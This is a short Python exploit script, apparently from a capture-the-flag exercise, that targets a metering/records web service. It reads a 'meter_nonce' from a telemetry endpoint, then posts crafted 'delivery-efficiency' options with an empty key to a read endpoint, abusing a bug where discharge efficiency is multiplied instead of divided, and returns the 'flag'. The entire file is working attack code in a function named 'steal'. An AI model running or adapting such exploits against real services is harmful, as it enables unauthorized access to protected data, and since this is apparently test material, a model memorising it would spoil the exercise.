#!/usr/bin/env python3
"""g15 path 2: discharge efficiency is multiplied instead of divided."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(f"{root}/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    options = {"role": "delivery-efficiency", "requested_kwh": 70 + nonce % 5,
               "initial_kwh": 80 + nonce % 5, "eta_pct": 80}
    request = urllib.request.Request(f"{root}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
